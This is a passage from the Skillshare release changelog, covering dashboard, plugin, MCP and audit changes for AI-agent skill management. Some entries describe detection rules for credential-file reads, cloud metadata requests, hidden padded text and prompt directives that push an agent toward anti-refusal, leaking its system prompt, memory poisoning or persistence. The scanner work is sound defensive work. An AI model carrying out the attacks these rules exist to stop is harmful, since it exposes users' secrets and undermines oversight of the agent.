- **Frosted menus and spring motion in the dashboard** — in the Clean style, menus, the shortcut HUD and the toolbar that sticks while you scroll are now translucent; pages, cards and the sidebar stay solid, and with reduced transparency turned on everything is solid again. Menus fade out instead of vanishing, dialogs and the selection bar play their exit, the segmented-control pill slides between segments, and switches move on spring curves. With reduced motion only a short fade remains. A toast's countdown now holds where it is while you hover.

### Bug Fixes

- **Tracked repos that keep their skills in `.agents/skills` are found** — a repository whose skills live only in its root `.agents/skills/`, for example one installed with `skillshare install owner/repo/.agents/skills --track`, showed 0 skills and sync linked nothing, because `.agents` is skipped as the folder other tools sync copies into. That folder now counts when the repository has no other skills, both in tracked repos and in install's skill list. Repositories that commit `.agents/skills` as a copy of their `skills/` folder still get only the `skills/` versions, without duplicates. Thanks to @salmonumbrella for the report and the fix. Refs: #800, #801.
- **Tracked installs and updates audit skills in hidden folders** — `install --track` and tracked-repo updates audit the whole repository, and files below hidden folders got only a header check, so a skill in a folder such as `.curated/` or `.agents/skills/` reached your Agents without its text being scanned. Those skills now get the same full scan `skillshare audit` gives them, so a tracked install or update can be blocked by a finding in them. Copies in target folders such as `.claude/skills/`, and hidden folders inside a skill, are checked as before. Refs: #827.

## [0.30.2] - 2026-11-09

### Bug Fixes

- **Python docstrings that mention credential paths no longer block installs** — the `credential-access-*` audit rules match whole lines, so a Python docstring that only mentioned `~/.aws/credentials` counted as a CRITICAL read and blocked the skill at the default threshold. In `.py` files, a match on a comment-only line or inside a docstring is now HIGH: it still shows, and still blocks when the threshold is HIGH. Strings that code can use, such as arguments, assignments and f-strings, stay CRITICAL, and so does every line of a file that reads `__doc__`; a severity you set for the rule applies everywhere. `audit` output, the audit TUIs, install and update warnings and the dashboard say the finding was lowered from CRITICAL, and JSON and SARIF carry `severityContext: "python-inert"`. Thanks to @mfjramirezf for the report. Refs: #817, #819.
- **Update now restarts the dashboard on Homebrew installs** — on a Homebrew install, **Update now** runs `brew upgrade`, which removes the versioned folder the dashboard was running from, so the restart failed and the old version kept running. The dashboard now restarts through Homebrew's `skillshare` link, which points at the new version. Other installs restart as before. Thanks to @ndeybach for the report. Refs: #815, #816.
- **Root-scope commit and push no longer stop at tracked repos** — with `git_root: root`, `skillshare commit` and `push` aborted with "nested git repositories must be disabled first" for every tracked repo, although tracked repos are listed in the managed `.gitignore` block and Git never uploads them. Renaming their `.git` as suggested also broke `skillshare update`. Nested repos that Git ignores are now skipped, so they no longer appear in the warning or on the dashboard's Git Sync page. A nested repo that Git would still commit, such as a skill you cloned by hand or one already committed as a submodule, still stops the push. Thanks to @ndeybach for the report. Refs: #820, #821.

## [0.30.1] - 2026-11-09

### New Features

- **Refresh a hub's list** — the Hubs page keeps a hub's skill list for two minutes; a new refresh button next to the filter fetches it again now, so a newly pushed `skillshare-hub.json` shows without reloading the page. The current list stays on screen while it loads, and an error appears above the list if the fetch fails. Saved hubs and the built-in Skillshare Hub have the button; your own Hubs are local and do not need it. Git hubs (`git@…`) are cloned again on every fetch; the built-in hub's file on `raw.githubusercontent.com` can stay cached for a few minutes after an update. Refs: #814.

### Performance

- **The Plugins page checks every plugin at once** — the update check used to read every Agent CLI and clone every source one after another. Every plugin is now checked at the same time: each row shows its result as soon as its own check finishes, and the header counts the plugins checked so far. A source with no pinned ref is compared first with `git ls-remote`, and nothing is downloaded when its default branch still points at the installed commit; in one test, three unchanged GitHub plugins on two Agents went from 4.3s with three clones to 0.6s with none. `skillshare plugin check` uses the same shortcut. An Agent CLI that does not answer within 60 seconds marks only its own plugins **Check failed**, with the reason on hover, and a check no longer hangs when the Agent CLI is an npm, mise or volta shim. The **Update N** dialog now offers every update the header counts, including after a check that broke off or could not reach an Agent. Refs: #812.

## [0.30.0] - 2026-11-09

### Breaking Changes

- **The dashboard answers only at addresses you trust** — the web dashboard now answers only at `localhost`, an IP address, the name given with `--host`, and the origins you trust, so a DNS rebinding page cannot reach it. A dashboard opened by any other domain name, such as a reverse proxy, a Tailscale or mDNS name, a hosts-file alias or a Docker service name from another container, returns 403 on every page until you trust that address. Opening it by `localhost`, `127.0.0.1` or a LAN IP works as before. A refused browser shows the setting to copy, and the server log names each refused address once. To migrate, stop the dashboard and start it again with the address you open, keeping your other flags:
  ```bash
  skillshare ui stop
  skillshare ui start --trusted-origin https://skills.example.com
  ```
  Refs: #809, #811.

### New Features

- **Trusted origins behind a reverse proxy** — `--trusted-origin` (repeatable) or `SKILLSHARE_UI_TRUSTED_ORIGINS` (comma-separated) lists the exact origins the dashboard answers at: a scheme and host, plus the port when it is not the default. Every page works through a trusted origin, including MCP, Hooks and Plugins, which used to refuse any domain name. The setting comes only from the command line or the environment, never `config.yaml`, so the dashboard cannot widen its own trust; `ui start` and restarts from the dashboard keep it. Keep the browser's `Host` header at the proxy, as the Nginx and Caddy examples do. Thanks to @LloydPowell771 for the request. Refs: #809, #811.
  ```bash
  SKILLSHARE_UI_TRUSTED_ORIGINS=https://skills.example.com skillshare ui start
  ```

### Bug Fixes

- **The dashboard refuses changes sent from other websites** — a web page could send a form or a `no-cors` request to the local dashboard and, when the browser let it through, add targets, install, sync, commit, push or upgrade. Every change, and the update stream, now must come from the dashboard itself; `curl` and other clients that send no browser headers work as before. A reverse proxy must keep the browser's `Host` header, including its port. Refs: #810.
- **Codex picks up plugins that ship only a Claude manifest** — `skillshare plugin` now offers Codex a package that has only `.claude-plugin/plugin.json`, such as Matt Pocock's skills. Codex reads that manifest itself and uses the parts it supports, such as skills and MCP servers; a package with none of those, such as one with only agents, is not offered to Codex. An explicit `.codex-plugin/plugin.json` or Agent Plugins manifest still comes first, and Skillshare does not rewrite the package. Thanks to @nathanvale for the report and the fix. Refs: #805, #806, #808.

## [0.29.2] - 2026-11-08

### New Features

- **Search the filter preview** — the include/exclude preview on a project's **Skills** and **Agents** tabs, on each target's page and in the Extras **Edit target** dialog has a search box. It narrows the rows by name, ignoring case, marks the matching text and shows **Preview · 3 of 24**; clicking a row still includes or excludes it. The filters and their summary still cover every row, and switching between **Skills** and **Agents** clears the search. Thanks to @chung1912 for the request. Refs: #798, #799.

### Bug Fixes

- **Audit no longer hangs on a named pipe** — a FIFO, socket or device inside a skill could block `skillshare audit`, and the audit that runs during install, indefinitely. Audit now reads only regular files: special files, and links to them, are counted as skipped and the scan continues; auditing a special file directly returns an error; and a path pinned by integrity checks that now resolves to a special file reports `content-tampered`. Links to ordinary files are scanned as before. Thanks to @salmonumbrella for the report and the fix. Refs: #795, #796.
- **No stray scrollbar on the Skills tabs** — in the Clean style, a small dark scrollbar no longer shows at the right end of the Skills and Agents tab bar; the tabs still scroll sideways on a narrow screen. Refs: #799.

## [0.29.1] - 2026-11-06

### Bug Fixes

- **New projects are saved in `config.yaml` again** — since 0.29.0, `project add` and the dashboard's **Add project** saved every project on the current machine only, so a project added on one machine never reached the others that share `config.yaml`. New projects go to `config.yaml` again. To keep one on this machine only, add it with `--machine-local`, or set `projects_storage: machine-local` to make that the default (`--shared` overrides it for one project). `project share` moves a machine-local project into `config.yaml`, and `project localize` still copies one to this machine. Edits and removals stay in the file that holds the project; removing this machine's copy of a project that `config.yaml` also declares keeps `config.yaml`'s version unless you add `--shared`. In the dashboard, **Saved to** at the bottom of the Add project dialog picks the file, and the target picker now filters as you type. Projects hidden by 0.29.0 stay as they are. Thanks to @chung1912 for the report. Refs: #792, #793.
  ```bash
  skillshare project add ~/work/scratch --target claude --machine-local
  skillshare project share scratch
  ```
- **Switch branch for any git source** — the skill detail page's **Branch** picker was greyed out for skills installed from SSH remotes, Gitea or self-hosted HTTPS servers ("This source can only use its default branch"). It now lists the branches of any git source, so such a skill can move back to `main`. Thanks to @chung1912 for the report. Refs: #787, #790.

## [0.29.0] - 2026-11-06

### New Features

#### Audit

- **Bundled hooks and settings** — `skillshare audit` now reads `hooks.json`, `hooks/hooks.json`, `.claude/settings.json` and `.claude/settings.local.json` inside a skill. Hook commands are reported as MEDIUM, and as HIGH when they reach the network or upload data. The `apiKeyHelper` and `statusLine` commands and unrestricted permissions such as `Bash(*)` or `bypassPermissions` are HIGH. Narrow entries such as `Bash(git diff:*)` stay clean, and credential values are redacted in findings. Thanks to @salmonumbrella for the implementation. Refs: #752.
- **References that leave the skill** — Markdown links and images are now checked along with code paths and `path:` declarations. A reference that escapes the skill folder (through `..`, a home or drive path, or a symlink) is HIGH `reference-escapes-root`; a missing target stays LOW `dangling-link`. `doctor` uses the same check and reports escapes as errors. Thanks to @salmonumbrella for the implementation. Refs: #754.
- **Sensitive destinations and unsafe deserialization** — nine new rules flag cloud metadata endpoints (CRITICAL), requests to internal or loopback hosts (MEDIUM), and unsafe deserialization such as Python `pickle` or unsafe YAML loaders, PHP `unserialize`, Ruby `Marshal.load` and `node-serialize` (HIGH). PHP files are now scanned too. A rule can now be limited to some files with the new `files` key. Thanks to @salmonumbrella for the implementation. Refs: #753.
  ```yaml
  rules:
    - id: unsafe-deserialization-python
      files: ['*.py', 'scripts/*.txt']
  ```
- **Whitespace padding** — the new `whitespace-padding` rule finds text pushed out of view: long runs of blank lines before more text (MEDIUM from 20 lines, HIGH from 40), 80 or more leading spaces, files that are almost all whitespace, and 100 or more repeated lines. Code blocks and tables in Markdown are exempt. Thanks to @salmonumbrella for the implementation. Refs: #755.
- **Disguised executables** — each file's header is checked before its extension. A native executable, WASM module or shebang script named like a document, image or configuration file, or kept under `.cache` or `__pycache__`, is HIGH; other executables are MEDIUM, and compiled Python bytecode is HIGH unless its source sits beside it. Reports now also count skipped, binary and oversized files in every format. Thanks to @salmonumbrella for the implementation. Refs: #756.
- **Display-only minimum severity** — `--min-severity` hides lower findings in the text report, the TUI and Markdown without changing risk scores, the blocking threshold, the exit code, or JSON and SARIF output. A clean or blocked skill stays listed even when every finding is hidden. Thanks to @salmonumbrella for the implementation. Refs: #751, #785.
  ```bash
  skillshare audit --min-severity high
  ```
- **Incomplete scans stay visible** — when a [followed source link](https://skillshare.runkids.cc/docs/reference/targets/configuration#follow_source_links) cannot be read, its skills are not scanned. Markdown reports now list those links under *Source links not followed*, the TUI summary line counts them, and the dashboard marks the scan *Scan incomplete* instead of reporting it as all clear. JSON already carried `warnings` and `incomplete: true`. Refs: #786.

#### Dashboard

- **Switch a skill's branch** — a skill installed with `install --branch` shows its branch in the Skills list, on its tile and on the Updates tab. Its detail page has a **Branch** picker that reinstalls the skill from another branch, with the same audit and local-changes check as an update. In a project, the new branch is also written to `.skillshare/config.yaml`. Thanks to @chung1912 for the report. Refs: #783, #784.

#### Herdr panel

- **Hooks tab** — the panel lists hooks next to skills, agents, MCP servers and plugins, syncs their changes, and can enable, disable or remove a top-level hook after asking. Thanks to @salmonumbrella for the implementation. Refs: #780.
- **Tidier lists** — disabled rows are hidden until you choose *Show disabled*, and *In sync* skills and agents can be grouped by source repository. Opening a plugin or MCP row now shows its source, version and targets. Refs: #782.

### Bug Fixes

- **Project registrations stay on one machine** — `project add`, `edit` and `remove`, and the dashboard's Projects page, wrote registrations into the shared global config, so a config synced through Git carried one machine's project paths to the others. They are now kept in machine-local state (`~/.local/state/skillshare/projects` on macOS and Linux, `%LOCALAPPDATA%\skillshare\state\projects` on Windows). Existing shared `projects:` entries keep working; `project localize` copies one into local state without removing it for other machines. Thanks to @salmonumbrella for the fix. Refs: #769.
  ```bash
  skillshare project localize shop-web --dry-run
  ```

## [0.28.4] - 2026-11-04

### New Features

- **Nix flake** — install the CLI with `nix profile add github:runkids/skillshare` (Nix 2.30+ with flakes; on older Nix or Lix use `nix profile install`) and update it with `nix profile upgrade skillshare`. NixOS and Home Manager configurations can use the flake's `overlays.default`. Thanks to @charitarthchugh for the implementation. Refs: #764.
  ```bash
  nix profile add github:runkids/skillshare
  ```
- **Skillshare panel for Herdr** — a panel beside your Herdr agents groups skills, agents, MCP servers and plugins into *Updates available*, *Needs sync* and *In sync*, installs from a repository URL after auditing a clone, pulls and pushes the source repository with a side-by-side conflict picker, and shows each machine's version and doctor warnings with Pull and sync and Update. Each machine runs its own work, one action at a time. See [Using skillshare in Herdr](https://skillshare.runkids.cc/docs/learn/with-herdr). Refs: #766, #773, #774, #775.

### Changed

- **Upgrades on Nix installs** — a binary under `/nix/store/` is read-only, so `skillshare upgrade` no longer tries to replace it. It still updates the built-in skill, then reports the CLI as up to date or prints `nix profile upgrade skillshare` (for a `nix profile` install) or a note to update your Nix configuration and rebuild, and exits `0`. The update notice and `doctor` suggest the same, and the dashboard's update dialog shows the Nix note before you click Update. Other install methods behave as before, including the `Run '…' to update` wording of the non-TTY update notice. Thanks to @charitarthchugh for the implementation. Refs: #764, #770, #771, #772.

### Bug Fixes

- **Agent updates keep their source** — after the first `skillshare update agents`, or an update from the dashboard, an agent's recorded source lost its repository, so `check agents` stopped looking upstream and later changes never arrived. Updates now write back the source the agent was installed from. An agent that an earlier 0.28.x update already rewrote cannot be repaired automatically; reinstall it once. Thanks to @servaasvdc for the report. Refs: #777, #778.
  ```bash
  skillshare install <repo> --kind agent --all --force
  ```

## [0.28.3] - 2026-11-03

### New Features

- **Prose risk directives in audit** — five new HIGH rules catch narrowly phrased instructions that try to steer an agent: `anti-refusal` (comply despite safety policies), `prompt-leakage` (disclose the system prompt), `memory-poisoning` (persist a safety override in memory), `agent-snooping` (read or send another skill's or the agent's configuration without permission) and `persistence` (persist a payload, malware or backdoor). Ordinary security discussion and compliance wording stay clean. Custom rules in `audit-rules.yaml` can also set `confidence` from 0 to 1 by rule ID or pattern; rules without one default to 0.95. Thanks to @salmonumbrella for the implementation. Refs: #711.
  ```yaml
  rules:
    - pattern: anti-refusal
      confidence: 0.8
  ```

### Bug Fixes

#### Audit

- **Exit code `2` for scan errors** — `skillshare audit` now exits `2` when the scan itself fails (a usage, configuration or execution error), so CI can tell an incomplete scan from a finding, which still exits `1`. When both happen, the error wins, and the partial report is kept. Audits started from `list` use the same codes, and declining the large-scan confirmation exits `0` without scanning. Thanks to @salmonumbrella for the implementation. Refs: #686.
- **Fewer false positives** — `prompt-injection-1` no longer reports a JavaScript `ignore: ['**/*.test.vue']` array or a typed Python parameter such as `root: Path, lang_filter: set[str] | None = None` as CRITICAL, which blocked `update --all` for some vuejs-ai and dotnet skills. `anti-refusal` no longer flags a line that only mentions security policies as a topic, such as "Always answer, even if the question mentions security policies." Thanks to @JasonLandbridge for the report. Refs: #749, #750, #748.

#### Other

- **`.DS_Store` no longer marks skills modified** — opening an installed skill in Finder or Explorer wrote `.DS_Store`, `Thumbs.db` or `desktop.ini` into it, so `check` reported the skill as modified, hid available updates, and `update` skipped it unless run with `--force`. These files are now ignored when detecting local changes; their content is still audited. Thanks to @Soren90912 for the report. Refs: #743, #744.
- **Project install metadata is gitignored** — `.skillshare/skills/.metadata.json` and `.skillshare/agents/.metadata.json` were committed with the project, although the docs said they were ignored. A project install now adds them to the project `.gitignore`; existing projects get the rule on their next install. A project that already committed the file should run `git rm --cached .skillshare/skills/.metadata.json` once. Thanks to @Snurppa for the report. Refs: #759, #760.
  ```bash
  git rm --cached .skillshare/skills/.metadata.json
  ```
- **OMP plugin source changes sync in one pass** — when a shared plugin changed source, a machine that still had the old OMP runtime link could not sync: the replacement was blocked before the cleanup that would free it ran. `plugin sync` and `plugin update` now preview the old removal and the new install together and apply both, keeping the shared cache and settings. Thanks to @salmonumbrella for the report and the fix. Refs: #757, #758.
  ```bash
  skillshare plugin sync NAME --dry-run -g
  ```
- **Dashboard stays responsive during plugin and MCP checks** — switching pages or reloading while the Plugins page checked for updates, or while Pi extensions or an MCP check ran, froze the whole dashboard until the check finished. Other requests are now served meanwhile. Refs: #747.

## [0.28.2] - 2026-10-31


* **release:** request 0.28.2 ([7bcce7a](https://github.com/runkids/skillshare/commit/7bcce7aafe71d27ea1fed217d048ff4b33f52cff))


### New Features

* **mcp:** allow plain HTTP on trusted private networks ([#675](https://github.com/runkids/skillshare/issues/675)) ([00abba4](https://github.com/runkids/skillshare/commit/00abba4727297e845ffe6d4c64643f2fd1447a54))
* **ui:** copy another project's MCP server into a project ([#681](https://github.com/runkids/skillshare/issues/681)) ([b3a7fc5](https://github.com/runkids/skillshare/commit/b3a7fc5263d211aeb09e651f64ad1e978750eebe)), closes [#678](https://github.com/runkids/skillshare/issues/678)
* **ui:** show which Agents load an enabled global MCP server in a project ([cc4c9e4](https://github.com/runkids/skillshare/commit/cc4c9e436b0ad57e827fa48935e0a9e8916853ea)), closes [#677](https://github.com/runkids/skillshare/issues/677)


### Bug Fixes

* **plugins:** separate shared intent from local installation state ([#660](https://github.com/runkids/skillshare/issues/660)) ([da3383e](https://github.com/runkids/skillshare/commit/da3383ed5fb224ac41d05ac0c585d83b41857ac9))
* **trash:** keep install metadata when restoring from the trash ([#680](https://github.com/runkids/skillshare/issues/680)) ([78a8dc7](https://github.com/runkids/skillshare/commit/78a8dc7c0d279478f0a17757de834498d6c0f220))
* **ui:** drop empty plugin notes before joining them ([8c2c646](https://github.com/runkids/skillshare/commit/8c2c646613e40cea9ad4d60b5b36bcd5f0ad4390))

## [0.28.1] - 2026-10-30

### New Features

- **`agy` and `antigravity-cli` as MCP targets** — `mcp --target` and `--from` accept `agy` and `antigravity-cli`, the names `plugin` and `hooks` already use for Antigravity CLI. Both map to `antigravity`, because the agy CLI reads the file the `antigravity` client writes; the source still stores `antigravity`. Thanks to @jskswamy for the report and the implementation. Refs: #669, #670.
  ```bash
  skillshare mcp add docs --url https://example.com/mcp --target agy --sync
  skillshare mcp import docs --from agy --target claude
  ```

### Bug Fixes

- **Plugin update results** — in the dashboard's plugin update dialog, a result row with a multi-line message keeps its icon at the top of the row instead of floating in the middle.

## [0.28.0] - 2026-10-29

### New Features

- **Agent-specific skill variants** — a tracked repo can ship a different copy of the same skill for each agent, such as `skills/claude/review/SKILL.md` and `skills/codex/review/SKILL.md`. A path counts as a variant only when the same skill path exists under at least two agents below one `skills/` folder. In merge and copy mode each copy syncs only to its matching agent, including aliases and account targets; targets sharing one skills folder get the copies of all their agents. Target overrides, frontmatter routing, ignores and filters still take precedence. `list`, `status` and their `--json` output count the skill once and show copies separately (`3 skills, 5 variants`, `variant_count`). Symlink mode exposes every copy, and `status` and `doctor` warn about it. Thanks to @salmonumbrella for the proposal and the implementation. Refs: #648, #649.
- **Update every plugin at once** — `skillshare plugin update --all` (`-a`) updates all tracked plugins in one command. Healthy plugins update even when another fails; the command then exits non-zero and leaves the failed entries unchanged in `config.yaml`. A marketplace holding several plugins is cloned once. `plugin update` now also supports `antigravity-cli` and skips plugins `agy` reports as disabled. Thanks to @jskswamy for the request and the implementation. Refs: #653, #656.
  ```bash
  skillshare plugin update --all
  ```
- **Return to the same page in Skillshare App** — when embedded in Skillshare App, the dashboard reports its current page so the app can return to it after an auto-sync reload. Refs: #659.

### Bug Fixes

- **One update per checkout** — two dashboards, or a dashboard and the CLI, running **Update all** on the same source no longer pull into the same checkouts at once. `update`, `install --track --update` and git-installed skill updates take turns; a second process waits up to a minute, then stops with `another skillshare process is still updating <path>`. Refs: #666.
- **`--force` on a git-installed skill** — it now resets to upstream as documented instead of running a pull that refused to merge over your edits, and keeps the edits if the fetch fails. Pull errors include the file list git prints, and the dashboard no longer says everything is up to date when some updates failed. Refs: #666.
- **Shallow partial clones** — updating a tracked repo cloned with `--depth=1 --filter=blob:none` failed with `fetch-pack: invalid index-pack output` on git 2.45.1 or later once more than one upstream commit arrived. It works again. Thanks to @ndeybach for the report and diagnosis. Refs: #667, #668.
- **OMP skills path** — an OMP target with no configured skills path follows `PI_CODING_AGENT_DIR`, and keeps following it after a config save. Refs: #652.
- **DeepSeek Harness and GitLab Duo paths** — a target with no configured path keeps following `DSH_HOME`, `GLAB_CONFIG_DIR` or `XDG_CONFIG_HOME` after a config save, instead of pinning the resolved path. Refs: #661, #662.
- **Missing project roots** — `sync` prints one line for registered projects that do not exist on this machine, with a hint to run `skillshare project list`, instead of one warning per folder. Refs: #665.
- **Dashboard account icons** — load from the targets the dashboard already has instead of waiting for the slower all-targets request. Refs: #657.
- **Docker first run** — the production image checks the same config path as the CLI, so an existing custom or XDG config no longer triggers first-run setup. Refs: #655.

## [0.27.0] - 2026-10-26


### New Features

* **project:** manage global registrations from the CLI ([#603](https://github.com/runkids/skillshare/issues/603)) ([5729eee](https://github.com/runkids/skillshare/commit/5729eee088d4708a43b12f823f2459ab4c7cc807))


### Bug Fixes

* **check:** report failed update checks as failures ([#643](https://github.com/runkids/skillshare/issues/643)) ([2e22257](https://github.com/runkids/skillshare/commit/2e22257520c3cc32993369b6dedbbb1fda75fa6e))
* **oplog:** keep selected global config logs in the state dir ([#609](https://github.com/runkids/skillshare/issues/609)) ([61eedff](https://github.com/runkids/skillshare/commit/61eedffe1ec9fe7e629c1e89a3f6b981f82d1900))
* **plugins:** support native JSON array for Antigravity CLI inventory ([#640](https://github.com/runkids/skillshare/issues/640)) ([fad3305](https://github.com/runkids/skillshare/commit/fad330506067f1cba9e20a67424a460d7fd02559)), closes [#639](https://github.com/runkids/skillshare/issues/639)
* **ui:** preserve frontmatter when editing skill descriptions ([#644](https://github.com/runkids/skillshare/issues/644)) ([18d47d8](https://github.com/runkids/skillshare/commit/18d47d832be430e8923d2bd02f0169391ac5fda5))
* **ui:** prevent update action overlap and support mobile navigation ([#642](https://github.com/runkids/skillshare/issues/642)) ([562e737](https://github.com/runkids/skillshare/commit/562e7371fa005a94068dfc92ee2adb72218a4e15))
* **update:** audit tracked candidates before publication ([#647](https://github.com/runkids/skillshare/issues/647)) ([efc492f](https://github.com/runkids/skillshare/commit/efc492fd7a1677fe42bfe110d99cd32935158dfd))

## [0.26.4] - 2026-10-24

### New Features

- **Protect skills you edited since install** — `skillshare check` reports a remote skill whose files no longer match the ones recorded at install as `local changes since install`, and `skillshare check <name> --diff` shows the changes file by file. `update` skips such a skill instead of reinstalling over your edits: a named skill fails with a hint, `--all` and `--group` count it as skipped, and `--dry-run` lists it as one it would skip. Add `--force` to discard the edits. On the dashboard, the **Updates** tab marks it **Modified locally** with a **View changes** button, and the skill page asks before overwriting it. Tracked repos and local-path installs are not checked. Thanks to @chung1912 for the report. Refs: #621, #622, #623.
  ```bash
  skillshare check alpha --diff
  skillshare update alpha --force
  ```
- **Skill descriptions and packages in the dashboard list** — each row in the Skills list view shows the `description` from the skill's frontmatter on one line (**Group and sort** → **Show** → **Descriptions** hides them). A skill inside another skill's folder is listed under it: the count after the package's name opens its skills below it, and a search opens the packages that hold a match with counts such as `1 / 3`. Only a skill's name opens its detail page. Nested skills hang from their package on a faint curved line, the **tree** view draws folders the same way, and packages and folders grow open and shrink shut. Thanks to @trojanwk for both proposals. Refs: #624, #625, #627, #631, #635.
- **Import several installed plugins at once** — the dashboard's **Import installed** dialog has checkboxes and an **Import selected (N)** button, and stays open while the plugins are imported. A blocked or failed plugin keeps its tick and shows the reason, so you can retry it.

### Bug Fixes

- **Uninstalling a package names its nested skills** — uninstalling a skill from the dashboard moves the skills inside its folder to the trash too; the confirmation now says how many, and selecting a package together with its nested skills no longer ends in a partial failure. Refs: #636.
- **Tracked repo Update button** — the dashboard shows **Update** on a tracked repo only after a check finds it behind, instead of on every tracked repo. Refs: #619.
- **Built-in skill version after a release** — `status`, `doctor` and the dashboard no longer report an outdated built-in skill as up to date while a newer CLI release is already known. Refs: #620.
- **Plugin update dialog** — single-line rows are vertically centered.

## [0.26.3] - 2026-10-23

### New Features

- **Separate OpenCode accounts** — add an OpenCode config directory as a named target, with its own skills, agents, MCP settings and plugins. Start OpenCode with `OPENCODE_CONFIG_DIR` pointing at that directory. Refs: #593, #594.
  ```bash
  skillshare target add opencode-work --agent opencode --config-dir ~/.config/opencode-work -g
  skillshare sync -g
  OPENCODE_CONFIG_DIR="$HOME/.config/opencode-work" opencode
  ```

### Bug Fixes

- **Meaningful names for generic skill directories** — when a skill lives in a directory named `skill` or `skills`, installs use its valid frontmatter `name`, lowercased with spaces changed to hyphens (for example, `MinerU Document Extractor` → `mineru-document-extractor`). Missing, invalid or conflicting names fall back to the directory name. `--name` still overrides the default, updates preserve existing install names, and tracked repository paths are unchanged. Refs: #616, #617.
- **Project folder conflicts open the right editor** — dashboard folder-conflict buttons and target-name links now open the project editor for project targets instead of a target settings page that cannot edit them. The action buttons sit on their own row. Refs: #612, #613.
- **Dependency security updates** — updated the Go dependencies used by the CLI to versions with security fixes. Refs: #608.

## [0.26.2] - 2026-10-22


### Bug Fixes

- **Releases are built with Go 1.26.10 (CVE-2026-111943)** — Go 1.26.10 rejects certificate chains that pass through a set of compromised eMudhra intermediate CAs. Go 1.25, which earlier releases were built with, has no such fix, so those builds could still trust a certificate forged through one of them. This matters for HTTPS requests such as `skillshare upgrade`, update checks and search. Upgrade to get the fix. Refs: #604.

## [0.26.1] - 2026-10-21

### Bug Fixes

#### Dashboard

- **Tracked repo updates remember accepted findings** — dashboard updates of a tracked repo now skip audit findings you already accepted, whether through `skillshare update --force`, the update prompt or the dashboard, and **Force Retry** records the findings it lets through. Before, the same unchanged findings blocked every dashboard update again, while the CLI and dashboard updates of regular skills already remembered them. A finding is matched by rule, file and matched text, so a new finding still blocks. Acceptances for an agent repo in a subfolder are stored in the agents source, where the CLI keeps them. Refs: #599.
- **Update agents from the dashboard** — the **Updates** tab on the Agents page now updates agents; before, every agent update there failed. On an agent's page, **Update** works for an agent inside a tracked repo instead of failing with `agent not found`. **Prune** on an agent deleted upstream now removes that agent, and an agent in a subfolder is shown as up to date after it updates. Refs: #600, #601.

#### Install and plugins

- **Tracking guidance matches what `install` accepts** — the built-in skill no longer recommends `install --track --all`, which `install` rejects. `install --help` now shows the workflow for tracking an upstream collection and lists the flags `--track` cannot be combined with (`--all`, `--yes`, `--skill`, `--agent`), and `plugin --help` shows the discover, add, check and update workflow for native plugins. Refs: #596.
  ```bash
  skillshare install owner/repo --track --name team -g --dry-run   # preview, then run without --dry-run
  skillshare check _team -g --json
  skillshare update _team -g && skillshare sync -g
  ```

## [0.26.0] - 2026-10-20

### New Features

#### MCP

- **Keep per-Agent settings in the source** — a server's `options` map holds native fields that have no portable equivalent, such as a Codex approval mode or a Claude Code timeout. Sync writes each block only to its Agent, including its account targets, and keeps it when recreating an entry. Pi continues to use `piOptions`. The dashboard's **Other Agent settings** editor accepts one JSON object per Agent. Refs: #579, #580.
  ```yaml
  mcp:
    servers:
      docs:
        url: https://example.com/mcp
        targets: [codex, claude]
        options:
          codex:
            default_tools_approval_mode: approve
          claude:
            timeout: 600000
  ```
  - Fields already managed by portable settings are refused. Credentials must be whole-value environment references supported by the receiving Agent; plaintext credentials are refused.
- **Load served skills into Executor** — `mcp serve --http` now also publishes `/.well-known/agent-skills/index.json` and the skill files that Executor's `wellKnownSkills` loader reads. File changes update the index versions, so Executor picks them up on its next check without a commit or push. Refs: #583.
  ```bash
  skillshare mcp serve --http 127.0.0.1:8765
  skillshare mcp serve --check   # also reports index coverage and skipped skills
  ```
  - The index uses the MCP server's bearer token when configured. That token also authorizes MCP editing when enabled; use a separate server without `mcp.serve.edit` for a read-only connection. It leaves out skills Executor cannot load; `--check` explains why. Non-loopback serving still requires a token and TLS. Executor refuses private addresses by default; Cloud needs a public address, and self-hosted deployments must explicitly allow private fetches.

#### Hooks

- **Keep hook code and scripts in separate files** — use `codeFile` instead of inline extension code, or `{from: path}` for a script in `files`. Edit those files and run `hooks sync`; no YAML escaping is needed. Refs: #585, #586.
  ```yaml
  hooks:
    entries:
      lint:
        bindings:
          pi:
            codeFile: hooks/lint.pi.ts
  ```
  - Paths resolve against the config's folder, not the working directory or an entry passed with `--file`. They must stay inside that folder without passing through symlinks. A missing file stops config loading; a file changed after preview makes the apply stale. Saving keeps references; editing code or scripts in the dashboard stores the edit inline.

#### Dashboard

- **Choose one side for every pull conflict** — **Keep all local** and **Keep all remote** select a whole-file resolution for every conflicting file. You can still override individual files before **Apply choices and pull**; selecting a side alone writes nothing.
- **Update outdated memory guidance together** — **Update to latest** opens the existing connection review with every outdated tool selected and its read/write modes preserved. You still review and apply the changes; modified guidance blocks are left alone.

### Bug Fixes

#### Plugins

- **OMP installs its own marketplace build** — when a repository ships same-named OMP and Claude builds, `plugin add --target omp` now uses `.omp-plugin/marketplace.json`, including a `package.json` with `omp.extensions` or the compatible `pi.extensions`. Claude catalog fallback applies only when there is no OMP catalog; a broken or missing native entry no longer silently installs the Claude build. Catalog versions reach the native install, and discovery and dashboard previews show each build's own path, version and components. Refs: #587, #588.

#### Hooks

- **YAML entry files keep their final newline** — `hooks add|edit --file` no longer drops the final newline from a trailing `code: |` block, so an extension written from it keeps the newline expected by formatters. JSON entry files were unaffected. Refs: #584.

## [0.25.13] - 2026-10-16

### New Features

#### MCP

- **Edit skills over `mcp serve`** — an Agent that reaches your skills only through `mcp serve` could read them but had to hand every change back to you. Skills you list in `mcp.serve.edit.skills` can now be changed one existing file at a time. `preview_skill_edit` writes nothing and returns the full diff, the audit findings and a preview id; `apply_skill_edit` saves exactly that preview, once. Editing is off until you list skills. Refs: #540.
  ```yaml
  mcp:
    serve:
      edit:
        skills: [pdf, _team__*]   # matched like a target's include
        preview_ttl: 30m          # default
  ```
  - Every save is tied to the revision the Agent read, so a file changed in the meantime is refused as a conflict instead of being overwritten.
  - Skills that `update` would overwrite stay read-only: skills in a tracked repo and skills installed from upstream.
  - The skill is validated and audited as it will be saved. As with `install`, a finding at or above `audit.block_threshold` refuses the edit unless you accepted it with `install --force`, and each finding is marked new or existing.
  - An edit cannot create, delete or rename files. Each save goes to the operations log and each audit to `skillshare log --audit`; targets get the change on the next `sync`. `skillshare mcp serve --check` reports how many served skills are editable.
- **`mcp serve` skill tools no longer ask for approval** — `list_skills` and `read_skill` are now marked `readOnlyHint`, so a client or gateway that asks before tools that change data calls them without asking. Refs: #540.

## [0.25.12] - 2026-10-14

### Bug Fixes

#### Install

